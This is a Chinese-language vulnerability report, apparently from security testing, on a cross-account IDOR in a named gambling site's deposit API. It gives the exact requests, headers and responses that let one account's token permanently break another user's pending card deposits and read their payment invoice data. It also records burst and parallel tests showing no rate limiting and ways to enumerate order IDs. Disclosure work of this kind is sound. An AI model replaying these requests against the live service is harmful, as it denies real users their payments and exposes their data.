## 链路定性
「破坏性跨账号 IDOR → 充值链路拒绝服务」：`#` alias 分支不校验 Authorization 归属（broken access control），但攻击者没有可支配受害者资金/余额（error 不计充值统计、balance 恒 0、withdraw_allowed=0），因此定性为逐单拒绝服务（DoS），非上分链。

## 前置条件（prerequisites）
1. 两个自建已登录低权限账号：受害者 B 与攻击者 A（A/B 均未过 KYC / balance=0 / withdraw_allowed=0）。
2. 攻击者需知道受害者 login 与其 pending 充值单 order_id（order_id 为全站连续整数序列，可与 login 枚举组合）。
3. 请求头固定：x-origin: https://ego.games、x-tz: -60、Content-Type: application/json；直连 --noproxy。
4. 破坏必须携带完整合法 deposit 参数（单次成本 ≈ 一次正常建单调用 ~1s），body 只带 alias 会回 1000120、B 侧保持 pending。

## 复现请求
**P1 建单基线（受害者 B 自己的 Bearer）**
POST /en-ie/user/wallet/deposit
Authorization: Bearer <B 的 JWT>
{"amount":20,"in_amount":null,"deposit_currency":"EUR","deposit_country":"IE","paymethod":"corefy_iframe"}
→ 200/303B：{"result":{"url":"https://checkout.processingpsp.co/hpp/...","cpi":"cpi_...","alias":"EG_<B_login>#<oid>","amount":20,"currency":"EUR"}}，oid 为全站连续整数。
随后 POST /en-ie/user/wallet/status {"order_id":"<oid>"} → {"result":{"status":"pending"}}（破坏前基线）。

**P2 破坏（攻击者 A 的 Bearer + 受害者 B 的 alias）**
POST /en-ie/user/wallet/deposit
Authorization: Bearer <A 的 JWT —— 与受害者无关的身份>
{"amount":20,"deposit_currency":"EUR","deposit_country":"IE","paymethod":"corefy_iframe","alias":"EG_<B_login>#<oid>"}
→ 200/3177B {"error":{"code":"UNKNOWN_ERROR","message":"409 - {\"data\":{\"type\":\"payment-invoices\",\"id\":\"cpi_...\",\"attributes\":{\"status\":\"process_pending\",\"reference_id\":\"EG_<B_login>#<oid>\",...}"}}（message 内嵌受害者完整 Corefy 发票 JSON：cpi/reference_id/customer(cus_*)/hpp_url/metadata —— 同时构成跨账号读）。
紧随其后 B 自己 POST /user/wallet/status {"order_id":"<oid>"} → {"result":{"status":"error"}}（pending 翻转）。

**P3 不可逆性三向验证（全部真实回显）**
1) B 推状态：POST /user/wallet/status {"order_id":"<oid>","status":"pending"|"success"} → 200/29B {"result":{"status":"error"}}（接口只读，error 为吸收态）。
2) B 自行取消：POST /user/wallet/cancel {"id":"<oid>"} → 200/65B {"error":{"code":2000501,"message":"Operation is not available"}}。
3) 发票消费即消失：B 用自己 Bearer 重读自有 error 单 alias → 200/61B {"error":{"code":5000009,"message":"Transaction not found!"}}；A 对同单二次跨读同样 5000009。
4) 污染持久化：B POST /user/history/finance {"type":"deposit","period":"specific","datefrom":"2026-01-01","dateto":"2026-12-31"} → total 增长，被污染单持久 status=error；B balance 恒 {"balance":0,"withdraw_allowed":0}；user/get stats.deposit_count=0 / first_deposit_date=None（error 单不计充值统计 → 无资金面，纯 DoS）。

**P5 自愈/申诉面（阴性）**
POST /user/support、/user/support/ticket、/user/ticket、/user/claim、/wallet/retry、/user/wallet/retry、/user/wallet/reinit、/user/deposit/retry → 全部 200/15B {"result":null}，md5=d2d7fdaa23b99cac69c491618f47542f，与 POST /zzz、POST /user/zzznotexist 逐字节相同（catch-all）→ flex API 内无客服/工单/重试路由；唯一真路由 /user/wallet/deposit/retry 回 1000120（即 deposit handler，只能再建新单）。受害者账号不被锁，污染后仍可正常新建单。

**P4 吞吐（零频控）**
零间隔 8 连击（A 的 Bearer，8 个不同 B_oid 的 alias）→ 8/8 各 200/3177B UNKNOWN_ERROR，wall=8.28s，平均延迟 1.03s ≈ 1 单/秒 ≈ 58 单/分 ≈ ~3500 单/时；3.5s 节奏 10/10；6 单零间隔 6/6；4 并行 4/4；16 并行 12/16（4 单客户端连接层超时 10.2s，疑本机出口/CF 边缘）。全程零 429/验证码/封禁/WAF 拦截。

**P6 通道边界**
mifinity 通道单（响应 2299B iframe_token、无 Corefy cpi）3 笔被跨读后 B 侧全部保持 pending、验证响应 200/303B 无 error 无发票 → 破坏面当前仅覆盖 corefy_iframe（HPP 卡通道）发票单。

**定性与证伪条件**：若将来 ① 同一 oid 的重复 init 不再触发 409 且本地订单保持 pending，或 ② /user/wallet/status 能让 error 单回到 pending/success，或 ③ alias 解析开始比对 Bearer 归属，则本 DoS 链失效。当前三条均已被实测排除。